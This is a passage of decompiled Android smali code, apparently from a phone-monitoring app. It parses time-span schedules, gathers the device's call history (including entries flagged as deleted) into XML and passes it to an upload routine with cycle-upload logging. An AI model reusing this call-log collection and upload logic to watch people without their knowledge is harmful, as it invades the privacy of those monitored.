    .line 27
    const-string v3, "</TimeSpanIndex>"

    .line 28
    .line 29
    invoke-virtual {p0, v3}, Ljava/lang/String;->indexOf(Ljava/lang/String;)I

    .line 30
    .line 31
    .line 32
    move-result v3

    .line 33
    const/4 v4, -0x1

    .line 34
    if-eq v2, v4, :cond_9

    .line 35
    .line 36
    if-ne v3, v4, :cond_1

    .line 37
    .line 38
    goto/16 :goto_2

    .line 39
    .line 40
    :cond_1
    add-int/lit8 v2, v2, 0xf

    .line 41
    .line 42
    invoke-virtual {p0, v2, v3}, Ljava/lang/String;->substring(II)Ljava/lang/String;

    .line 43
    .line 44
    .line 45
    move-result-object v2

    .line 46
    const-string v3, "<StartTime>"

    .line 47
    .line 48
    invoke-virtual {p0, v3}, Ljava/lang/String;->indexOf(Ljava/lang/String;)I

    .line 49
    .line 50
    .line 51
    move-result v3

    .line 52
    const-string v5, "</StartTime>"

    .line 53
    .line 54
    invoke-virtual {p0, v5}, Ljava/lang/String;->indexOf(Ljava/lang/String;)I

    .line 55
    .line 56
    .line 57
    move-result v5

    .line 58
    if-eq v3, v4, :cond_9

    .line 59
    .line 60
    if-ne v5, v4, :cond_2

    .line 61
    .line 62
    goto/16 :goto_2

    .line 63
    .line 64
    :cond_2
    const-string v6, "<Hour>"

    .line 65
    .line 66
    invoke-virtual {p0, v6}, Ljava/lang/String;->indexOf(Ljava/lang/String;)I

    .line 67
    .line 68
    .line 69
    move-result v7

    .line 70
    const-string v8, "</Hour>"

    .line 71
    .line 72
    invoke-virtual {p0, v8}, Ljava/lang/String;->indexOf(Ljava/lang/String;)I

    .line 73
    .line 74
    .line 75
    move-result v9

    .line 76
    if-eq v3, v4, :cond_9

    .line 77
    .line 78
    if-ne v5, v4, :cond_3

    .line 79
    .line 80
    goto/16 :goto_2

    .line 81
    .line 82
    :cond_3
    add-int/lit8 v7, v7, 0x6

    .line 83
    .line 84
    invoke-virtual {p0, v7, v9}, Ljava/lang/String;->substring(II)Ljava/lang/String;

    .line 85
    .line 86
    .line 87
    move-result-object v7

    .line 88
    const-string v9, "<Minute>"

    .line 89
    .line 90
    invoke-virtual {p0, v9}, Ljava/lang/String;->indexOf(Ljava/lang/String;)I

    .line 91
    .line 92
    .line 93
    move-result v10

    .line 94
    const-string v11, "</Minute>"

    .line 95
    .line 96
    invoke-virtual {p0, v11}, Ljava/lang/String;->indexOf(Ljava/lang/String;)I

    .line 97
    .line 98
    .line 99
    move-result v12

    .line 100
    if-eq v10, v4, :cond_9

    .line 101
    .line 102
    if-ne v12, v4, :cond_4

    .line 103
    .line 104
    goto/16 :goto_2

    .line 105
    .line 106
    :cond_4
    add-int/lit8 v10, v10, 0x8

    .line 107
    .line 108
    invoke-virtual {p0, v10, v12}, Ljava/lang/String;->substring(II)Ljava/lang/String;

    .line 109
    .line 110
    .line 111
    move-result-object v10

    .line 112
    const-string v13, "<EndTime>"

    .line 113
    .line 114
    invoke-virtual {p0, v13}, Ljava/lang/String;->indexOf(Ljava/lang/String;)I

    .line 115
    .line 116
    .line 117
    move-result v13

    .line 118
    const-string v14, "</EndTime>"

    .line 119
    .line 120
    invoke-virtual {p0, v14}, Ljava/lang/String;->indexOf(Ljava/lang/String;)I

    .line 121
    .line 122
    .line 123
    move-result v14

    .line 124
    if-eq v13, v4, :cond_9

    .line 125
    .line 126
    if-ne v14, v4, :cond_5

    .line 127
    .line 128
    goto/16 :goto_2

    .line 129
    .line 130
    :cond_5
    add-int/lit8 v12, v12, 0x5

    .line 131
    .line 132
    invoke-virtual {p0, v12}, Ljava/lang/String;->substring(I)Ljava/lang/String;

    .line 133
    .line 134
    .line 135
    move-result-object p0

    .line 136
    invoke-virtual {p0, v6}, Ljava/lang/String;->indexOf(Ljava/lang/String;)I

    .line 137
    .line 138
    .line 139
    move-result v6

    .line 140
    invoke-virtual {p0, v8}, Ljava/lang/String;->indexOf(Ljava/lang/String;)I

    .line 141
    .line 142
    .line 143
    move-result v8

    .line 144
    if-eq v3, v4, :cond_9

    .line 145
    .line 146
    if-ne v5, v4, :cond_6

    .line 147
    .line 148
    goto/16 :goto_2

    .line 149
    .line 150
    :cond_6
    add-int/lit8 v6, v6, 0x6

    .line 151
    .line 152
    invoke-virtual {p0, v6, v8}, Ljava/lang/String;->substring(II)Ljava/lang/String;

    .line 153
    .line 154
    .line 155
    move-result-object v3

    .line 156
    invoke-virtual {p0, v9}, Ljava/lang/String;->indexOf(Ljava/lang/String;)I

    .line 157
    .line 158
    .line 159
    move-result v5

    .line 160
    invoke-virtual {p0, v11}, Ljava/lang/String;->indexOf(Ljava/lang/String;)I

    .line 161
    .line 162
    .line 163
    move-result v6

    .line 164
    if-eq v5, v4, :cond_9

    .line 165
    .line 166
    if-ne v6, v4, :cond_7

    .line 167
    .line 168
    goto :goto_2

    .line 169
    :cond_7
    add-int/lit8 v5, v5, 0x8

    .line 170
    .line 171
    invoke-virtual {p0, v5, v6}, Ljava/lang/String;->substring(II)Ljava/lang/String;

    .line 172
    .line 173
    .line 174
    move-result-object v4

    .line 175
    const-string v5, "<Name>"

    .line 176
    .line 177
    const-string v8, "</Name>"

    .line 178
    .line 179
    invoke-static {p0, v5, v8}, Lt/z;->i(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    .line 180
    .line 181
    .line 182
    move-result-object v5

    .line 183
    add-int/lit8 v6, v6, 0x5

    .line 184
    .line 185
    invoke-virtual {p0, v6}, Ljava/lang/String;->substring(I)Ljava/lang/String;

    .line 186
    .line 187
    .line 188
    move-result-object p0

    .line 189
    new-instance v6, Lj1/u;

    .line 190
    .line 191
    invoke-direct {v6}, Lj1/u;-><init>()V

    .line 192
    .line 193
    .line 194
    iput-object v5, v6, Lj1/u;->c:Ljava/lang/String;

    .line 195
    .line 196
    iput-object v2, v6, Lj1/u;->e:Ljava/lang/String;

    .line 197
    .line 198
    iput-object v7, v6, Lj1/u;->j:Ljava/lang/String;

    .line 199
    .line 200
    iput-object v10, v6, Lj1/u;->k:Ljava/lang/String;

    .line 201
    .line 202
    iput-object v3, v6, Lj1/u;->n:Ljava/lang/String;

    .line 203
    .line 204
    iput-object v4, v6, Lj1/u;->o:Ljava/lang/String;

    .line 205
    .line 206
    invoke-static {v7}, Ljava/lang/Integer;->parseInt(Ljava/lang/String;)I

    .line 207
    .line 208
    .line 209
    move-result v8

    .line 210
    iget-object v9, v6, Lj1/u;->n:Ljava/lang/String;

    .line 211
    .line 212
    invoke-static {v9}, Ljava/lang/Integer;->parseInt(Ljava/lang/String;)I

    .line 213
    .line 214
    .line 215
    move-result v9

    .line 216
    if-le v8, v9, :cond_8

    .line 217
    .line 218
    new-instance v6, Lj1/u;

    .line 219
    .line 220
    invoke-direct {v6}, Lj1/u;-><init>()V

    .line 221
    .line 222
    .line 223
    iput-object v5, v6, Lj1/u;->c:Ljava/lang/String;

    .line 224
    .line 225
    iput-object v2, v6, Lj1/u;->e:Ljava/lang/String;

    .line 226
    .line 227
    iput-object v7, v6, Lj1/u;->j:Ljava/lang/String;

    .line 228
    .line 229
    iput-object v10, v6, Lj1/u;->k:Ljava/lang/String;

    .line 230
    .line 231
    const-string v7, "24"

    .line 232
    .line 233
    iput-object v7, v6, Lj1/u;->n:Ljava/lang/String;

    .line 234
    .line 235
    const-string v7, "00"

    .line 236
    .line 237
    iput-object v7, v6, Lj1/u;->o:Ljava/lang/String;

    .line 238
    .line 239
    invoke-virtual {v0, v6}, Ljava/util/Vector;->add(Ljava/lang/Object;)Z

    .line 240
    .line 241
    .line 242
    new-instance v6, Lj1/u;

    .line 243
    .line 244
    invoke-direct {v6}, Lj1/u;-><init>()V

    .line 245
    .line 246
    .line 247
    iput-object v5, v6, Lj1/u;->c:Ljava/lang/String;

    .line 248
    .line 249
    iput-object v2, v6, Lj1/u;->e:Ljava/lang/String;

    .line 250
    .line 251
    iput-object v7, v6, Lj1/u;->j:Ljava/lang/String;

    .line 252
    .line 253
    iput-object v7, v6, Lj1/u;->k:Ljava/lang/String;

    .line 254
    .line 255
    iput-object v3, v6, Lj1/u;->n:Ljava/lang/String;

    .line 256
    .line 257
    iput-object v4, v6, Lj1/u;->o:Ljava/lang/String;

    .line 258
    .line 259
    invoke-virtual {v0, v6}, Ljava/util/Vector;->add(Ljava/lang/Object;)Z

    .line 260
    .line 261
    .line 262
    goto :goto_1

    .line 263
    :cond_8
    invoke-virtual {v0, v6}, Ljava/util/Vector;->add(Ljava/lang/Object;)Z

    .line 264
    .line 265
    .line 266
    :goto_1
    invoke-virtual {p0, v1}, Ljava/lang/String;->indexOf(Ljava/lang/String;)I

    .line 267
    .line 268
    .line 269
    move-result v2

    .line 270
    goto/16 :goto_0

    .line 271
    .line 272
    :cond_9
    :goto_2
    return-object v0
.end method

.method public static m(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Landroid/content/Context;)Ljava/lang/String;
    .locals 12

    .line 1
    invoke-static {p3}, Ln1/g;->n0(Landroid/content/Context;)Z

    .line 2
    .line 3
    .line 4
    move-result p1

    .line 5
    const-string v0, ""

    .line 6
    .line 7
    if-eqz p1, :cond_8

    .line 8
    .line 9
    invoke-static {}, Ln1/g;->p()Z

    .line 10
    .line 11
    .line 12
    move-result p1

    .line 13
    if-nez p1, :cond_0

    .line 14
    .line 15
    goto/16 :goto_3

    .line 16
    .line 17
    :cond_0
    new-instance p1, Ln1/c;

    .line 18
    .line 19
    invoke-direct {p1, p3}, Ln1/c;-><init>(Landroid/content/Context;)V

    .line 20
    .line 21
    .line 22
    new-instance v1, Ljava/lang/StringBuilder;

    .line 23
    .line 24
    invoke-direct {v1, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 25
    .line 26
    .line 27
    invoke-static {}, Ln1/f;->V()Ljava/lang/String;

    .line 28
    .line 29
    .line 30
    move-result-object v2

    .line 31
    const-string v3, "callhistory"

    .line 32
    .line 33
    invoke-virtual {p1, v3, v2, v0}, Ln1/c;->E(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Ljava/util/Vector;

    .line 34
    .line 35
    .line 36
    move-result-object p1

    .line 37
    invoke-virtual {p1}, Ljava/util/Vector;->size()I

    .line 38
    .line 39
    .line 40
    move-result v3

    .line 41
    if-nez v3, :cond_1

    .line 42
    .line 43
    return-object v0

    .line 44
    :cond_1
    const/4 v4, 0x0

    .line 45
    const/4 v5, 0x0

    .line 46
    :goto_0
    invoke-virtual {p1}, Ljava/util/Vector;->size()I

    .line 47
    .line 48
    .line 49
    move-result v6

    .line 50
    if-ge v5, v6, :cond_5

    .line 51
    .line 52
    invoke-virtual {p1, v5}, Ljava/util/Vector;->get(I)Ljava/lang/Object;

    .line 53
    .line 54
    .line 55
    move-result-object v6

    .line 56
    check-cast v6, Lj1/u;

    .line 57
    .line 58
    new-instance v7, Ljava/lang/StringBuilder;

    .line 59
    .line 60
    const-string v8, "<CallHistory><log_type>1</log_type><Duration>"

    .line 61
    .line 62
    invoke-direct {v7, v8}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 63
    .line 64
    .line 65
    iget-object v8, v6, Lj1/u;->c:Ljava/lang/String;

    .line 66
    .line 67
    invoke-static {v8}, Lj1/t;->k(Ljava/lang/String;)Ljava/lang/String;

    .line 68
    .line 69
    .line 70
    move-result-object v8

    .line 71
    invoke-virtual {v7, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 72
    .line 73
    .line 74
    const-string v8, "</Duration><Flag>"

    .line 75
    .line 76
    invoke-virtual {v7, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 77
    .line 78
    .line 79
    iget-object v8, v6, Lj1/u;->a:Ljava/lang/String;

    .line 80
    .line 81
    const-string v9, "Incoming"

    .line 82
    .line 83
    invoke-virtual {v8, v9}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 84
    .line 85
    .line 86
    move-result v8

    .line 87
    xor-int/lit8 v8, v8, 0x1

    .line 88
    .line 89
    invoke-virtual {v7, v8}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    .line 90
    .line 91
    .line 92
    const-string v8, "</Flag><Deleted>"

    .line 93
    .line 94
    invoke-virtual {v7, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 95
    .line 96
    .line 97
    iget-object v8, v6, Lj1/u;->m:Ljava/lang/String;

    .line 98
    .line 99
    const-string v9, "4"

    .line 100
    .line 101
    invoke-virtual {v8, v9}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 102
    .line 103
    .line 104
    move-result v8

    .line 105
    invoke-virtual {v7, v8}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    .line 106
    .line 107
    .line 108
    const-string v8, "</Deleted><Contact>"

    .line 109
    .line 110
    invoke-virtual {v7, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 111
    .line 112
    .line 113
    iget-object v8, v6, Lj1/u;->b:Ljava/lang/String;

    .line 114
    .line 115
    invoke-static {v8}, Landroid/text/TextUtils;->isEmpty(Ljava/lang/CharSequence;)Z

    .line 116
    .line 117
    .line 118
    move-result v8

    .line 119
    if-nez v8, :cond_2

    .line 120
    .line 121
    iget-object v8, v6, Lj1/u;->b:Ljava/lang/String;

    .line 122
    .line 123
    const-string v9, "_"

    .line 124
    .line 125
    invoke-virtual {v8, v9}, Ljava/lang/String;->indexOf(Ljava/lang/String;)I

    .line 126
    .line 127
    .line 128
    move-result v8

    .line 129
    if-lez v8, :cond_2

    .line 130
    .line 131
    iget-object v9, v6, Lj1/u;->b:Ljava/lang/String;

    .line 132
    .line 133
    invoke-virtual {v9, v4, v8}, Ljava/lang/String;->substring(II)Ljava/lang/String;

    .line 134
    .line 135
    .line 136
    move-result-object v8

    .line 137
    iput-object v8, v6, Lj1/u;->b:Ljava/lang/String;

    .line 138
    .line 139
    :cond_2
    iget-object v8, v6, Lj1/u;->b:Ljava/lang/String;

    .line 140
    .line 141
    invoke-static {v8}, Lj1/t;->k(Ljava/lang/String;)Ljava/lang/String;

    .line 142
    .line 143
    .line 144
    move-result-object v8

    .line 145
    invoke-static {v8}, Lj1/t;->o(Ljava/lang/String;)Ljava/lang/String;

    .line 146
    .line 147
    .line 148
    move-result-object v8

    .line 149
    invoke-virtual {v7, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 150
    .line 151
    .line 152
    const-string v8, "</Contact><TimeStamp>"

    .line 153
    .line 154
    invoke-virtual {v7, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 155
    .line 156
    .line 157
    iget-object v8, v6, Lj1/u;->d:Ljava/lang/String;

    .line 158
    .line 159
    invoke-virtual {v8, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 160
    .line 161
    .line 162
    move-result v8

    .line 163
    if-eqz v8, :cond_3

    .line 164
    .line 165
    goto :goto_2

    .line 166
    :cond_3
    iget-object v2, v6, Lj1/u;->d:Ljava/lang/String;

    .line 167
    .line 168
    invoke-virtual {v2}, Ljava/lang/String;->length()I

    .line 169
    .line 170
    .line 171
    move-result v2

    .line 172
    const/16 v8, 0xd

    .line 173
    .line 174
    if-ne v2, v8, :cond_4

    .line 175
    .line 176
    invoke-virtual {v7, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 177
    .line 178
    .line 179
    iget-object v2, v6, Lj1/u;->d:Ljava/lang/String;

    .line 180
    .line 181
    invoke-static {v2}, Ljava/lang/Long;->valueOf(Ljava/lang/String;)Ljava/lang/Long;

    .line 182
    .line 183
    .line 184
    move-result-object v2

    .line 185
    invoke-virtual {v2}, Ljava/lang/Long;->longValue()J

    .line 186
    .line 187
    .line 188
    move-result-wide v8

    .line 189
    long-to-double v8, v8

    .line 190
    const-wide v10, 0x3f50624dd2f1a9fcL    # 0.001

    .line 191
    .line 192
    .line 193
    .line 194
    .line 195
    mul-double v8, v8, v10

    .line 196
    .line 197
    invoke-static {v8, v9}, Ljava/lang/Math;->round(D)J

    .line 198
    .line 199
    .line 200
    move-result-wide v8

    .line 201
    invoke-virtual {v7, v8, v9}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    .line 202
    .line 203
    .line 204
    goto :goto_1

    .line 205
    :cond_4
    iget-object v2, v6, Lj1/u;->d:Ljava/lang/String;

    .line 206
    .line 207
    invoke-virtual {v7, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 208
    .line 209
    .line 210
    :goto_1
    iget-object v2, v6, Lj1/u;->d:Ljava/lang/String;

    .line 211
    .line 212
    :goto_2
    const-string v6, "</TimeStamp></CallHistory>"

    .line 213
    .line 214
    invoke-virtual {v7, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 215
    .line 216
    .line 217
    invoke-virtual {v1, v7}, Ljava/lang/StringBuilder;->append(Ljava/lang/CharSequence;)Ljava/lang/StringBuilder;

    .line 218
    .line 219
    .line 220
    add-int/lit8 v5, v5, 0x1

    .line 221
    .line 222
    goto/16 :goto_0

    .line 223
    .line 224
    :cond_5
    invoke-static {v1}, Ljava/lang/String;->valueOf(Ljava/lang/Object;)Ljava/lang/String;

    .line 225
    .line 226
    .line 227
    move-result-object v9

    .line 228
    sget-object v10, Ll/e;->q:Ljava/lang/String;

    .line 229
    .line 230
    new-instance v1, Ljava/lang/StringBuilder;

    .line 231
    .line 232
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    .line 233
    .line 234
    .line 235
    const-string v5, " Callhistoryt_"

    .line 236
    .line 237
    invoke-virtual {v1, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 238
    .line 239
    .line 240
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 241
    .line 242
    .line 243
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 244
    .line 245
    .line 246
    move-result-object v11

    .line 247
    move-object v6, p3

    .line 248
    move-object v7, p0

    .line 249
    move-object v8, p2

    .line 250
    invoke-static/range {v6 .. v11}, Lw/f;->W(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    .line 251
    .line 252
    .line 253
    move-result p0

    .line 254
    sput-boolean p0, Lw/f;->g:Z

    .line 255
    .line 256
    sget-boolean p0, Lw/f;->g:Z

    .line 257
    .line 258
    if-eqz p0, :cond_8

    .line 259
    .line 260
    invoke-virtual {p1}, Ljava/util/Vector;->size()I

    .line 261
    .line 262
    .line 263
    move-result p0

    .line 264
    if-lez p0, :cond_6

    .line 265
    .line 266
    invoke-virtual {p1, v4}, Ljava/util/Vector;->get(I)Ljava/lang/Object;

    .line 267
    .line 268
    .line 269
    move-result-object p0

    .line 270
    check-cast p0, Lj1/u;

    .line 271
    .line 272
    iget-object v2, p0, Lj1/u;->d:Ljava/lang/String;

    .line 273
    .line 274
    invoke-static {v2}, Ln1/f;->y1(Ljava/lang/String;)V

    .line 275
    .line 276
    .line 277
    :cond_6
    invoke-static {}, Lj1/k;->f()Z

    .line 278
    .line 279
    .line 280
    move-result p0

    .line 281
    if-eqz p0, :cond_7

    .line 282
    .line 283
    new-instance p0, Ljava/lang/StringBuilder;

    .line 284
    .line 285
    invoke-direct {p0}, Ljava/lang/StringBuilder;-><init>()V

    .line 286
    .line 287
    .line 288
    const-string p1, "Upload Call End."

    .line 289
    .line 290
    invoke-virtual {p0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 291
    .line 292
    .line 293
    invoke-virtual {p0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 294
    .line 295
    .line 296
    invoke-virtual {p0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 297
    .line 298
    .line 299
    move-result-object p0

    .line 300
    const-string p1, "AccUpload.txt"

    .line 301
    .line 302
    const-string p2, "CycleUpload"

    .line 303
    .line 304
    invoke-static {p3, p2, p0, p1}, Lj1/k;->g(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)V

    .line 305
    .line 306
    .line 307
    :cond_7
    sget-object p0, Ll/c;->N:Ljava/lang/String;

    .line 308
    .line 309
    new-instance p1, Ljava/lang/StringBuilder;

    .line 310
    .line 311
    invoke-direct {p1}, Ljava/lang/StringBuilder;-><init>()V

    .line 312
    .line 313
    .line 314
    const-string p2, "CallHistory:"

    .line 315
    .line 316
    invoke-virtual {p1, p2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 317
    .line 318
    .line 319
    invoke-virtual {p1, v3}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    .line 320
    .line 321
    .line 322
    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 323
    .line 324
    .line 325
    move-result-object p1

    .line 326
    invoke-static {p3, p0, p1}, Lt/y;->a(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;)V

    .line 327
    .line 328
    .line 329
    :cond_8
    :goto_3
    return-object v0
.end method

.method public static n(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Landroid/content/Context;)Ljava/lang/String;
    .locals 16

    .line 1
    move-object/from16 v6, p3

    .line 2
    .line 3
    invoke-static/range {p3 .. p3}, Ln1/g;->n0(Landroid/content/Context;)Z

    .line 4
    .line 5
    .line 6
    move-result v0

    .line 7
    const-string v7, ""

    .line 8
    .line 9
    if-eqz v0, :cond_9

    .line 10
    .line 11
    invoke-static {}, Ln1/g;->p()Z

    .line 12
    .line 13
    .line 14
    move-result v0

    .line 15
    if-nez v0, :cond_0

    .line 16
    .line 17
    goto/16 :goto_3

    .line 18
    .line 19
    :cond_0
    new-instance v14, Ln1/c;

    .line 20
    .line 21
    invoke-direct {v14, v6}, Ln1/c;-><init>(Landroid/content/Context;)V

    .line 22
    .line 23
    .line 24
    const-string v0, "callhistory"

    .line 25
    .line 26
    const-string v1, "0"

    .line 27
    .line 28
    invoke-virtual {v14, v0, v1, v7}, Ln1/c;->E(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Ljava/util/Vector;

    .line 29
    .line 30
    .line 31
    move-result-object v15

    .line 32
    invoke-static {}, Lj1/k;->f()Z

    .line 33
    .line 34
    .line 35
    move-result v0

    .line 36
    const-string v13, "CycleUpload"

    .line 37
    .line 38
    if-eqz v0, :cond_1

    .line 39
    .line 40
    new-instance v0, Ljava/lang/StringBuilder;

    .line 41
    .line 42
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    .line 43
    .line 44
    .line 45
    const-string v1, "Upload del Call:"

    .line 46
    .line 47
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 48
    .line 49
    .line 50
    invoke-virtual {v15}, Ljava/util/Vector;->size()I

    .line 51
    .line 52
    .line 53
    move-result v1

    .line 54
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    .line 55
    .line 56
    .line 57
    const-string v1, "  bUploadStaust:"

    .line 58
    .line 59
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 60
    .line 61
    .line 62
    sget-boolean v1, Lw/f;->g:Z

    .line 63
    .line 64
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Z)Ljava/lang/StringBuilder;

    .line 65
    .line 66
    .line 67
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 68
    .line 69
    .line 70
    move-result-object v0

    .line 71
    sget-object v1, Lb0/a;->c:Ljava/lang/String;

    .line 72
    .line 73
    invoke-static {v6, v13, v0, v1}, Lj1/k;->g(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)V

    .line 74
    .line 75
    .line 76
    :cond_1
    invoke-virtual {v15}, Ljava/util/Vector;->size()I

    .line 77
    .line 78
    .line 79
    move-result v0

    .line 80
    if-nez v0, :cond_2

    .line 81
    .line 82
    return-object v7

    .line 83
    :cond_2
    const/4 v12, 0x0

    .line 84
    const/4 v11, 0x0

    .line 85
    :goto_0
    invoke-virtual {v15}, Ljava/util/Vector;->size()I

    .line 86
    .line 87
    .line 88
    move-result v0

    .line 89
    if-ge v11, v0, :cond_8

    .line 90
    .line 91
    invoke-virtual {v15, v11}, Ljava/util/Vector;->get(I)Ljava/lang/Object;

    .line 92
    .line 93
    .line 94
    move-result-object v0

    .line 95
    move-object v8, v0

    .line 96
    check-cast v8, Lj1/u;

    .line 97
    .line 98
    iget-object v0, v8, Lj1/u;->m:Ljava/lang/String;

    .line 99
    .line 100
    const-string v1, "4"

    .line 101
    .line 102
    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 103
    .line 104
    .line 105
    move-result v0

    .line 106
    if-nez v0, :cond_3

    .line 107
    .line 108
    move v3, v11

    .line 109
    move-object v0, v13

    .line 110
    const/4 v2, 0x0

    .line 111
    goto/16 :goto_2

    .line 112
    .line 113
    :cond_3
    new-instance v0, Ljava/lang/StringBuilder;

    .line 114
    .line 115
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    .line 116
    .line 117
    .line 118
    const-string v2, "<CallHistory><log_type>1</log_type><Duration>"

    .line 119
    .line 120
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 121
    .line 122
    .line 123
    iget-object v2, v8, Lj1/u;->c:Ljava/lang/String;

    .line 124
    .line 125
    invoke-static {v2}, Lj1/t;->k(Ljava/lang/String;)Ljava/lang/String;

    .line 126
    .line 127
    .line 128
    move-result-object v2

    .line 129
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 130
    .line 131
    .line 132
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 133
    .line 134
    .line 135
    move-result-object v0

    .line 136
    new-instance v2, Ljava/lang/StringBuilder;

    .line 137
    .line 138
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 139
    .line 140
    .line 141
    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 142
    .line 143
    .line 144
    const-string v0, "</Duration><Flag>"

    .line 145
    .line 146
    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 147
    .line 148
    .line 149
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 150
    .line 151
    .line 152
    move-result-object v0

    .line 153
    new-instance v2, Ljava/lang/StringBuilder;

    .line 154
    .line 155
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 156
    .line 157
    .line 158
    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 159
    .line 160
    .line 161
    iget-object v0, v8, Lj1/u;->a:Ljava/lang/String;

    .line 162
    .line 163
    const-string v3, "Incoming"

    .line 164
    .line 165
    invoke-virtual {v0, v3}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 166
    .line 167
    .line 168
    move-result v0

    .line 169
    xor-int/lit8 v0, v0, 0x1

    .line 170
    .line 171
    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    .line 172
    .line 173
    .line 174
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 175
    .line 176
    .line 177
    move-result-object v0

    .line 178
    new-instance v2, Ljava/lang/StringBuilder;

    .line 179
    .line 180
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 181
    .line 182
    .line 183
    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 184
    .line 185
    .line 186
    const-string v0, "</Flag><Deleted>"

    .line 187
    .line 188
    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 189
    .line 190
    .line 191
    iget-object v0, v8, Lj1/u;->m:Ljava/lang/String;

    .line 192
    .line 193
    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 194
    .line 195
    .line 196
    move-result v0

    .line 197
    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    .line 198
    .line 199
    .line 200
    const-string v0, "</Deleted><Contact>"

    .line 201
    .line 202
    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 203
    .line 204
    .line 205
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 206
    .line 207
    .line 208
    move-result-object v0

    .line 209
    iget-object v1, v8, Lj1/u;->b:Ljava/lang/String;

    .line 210
    .line 211
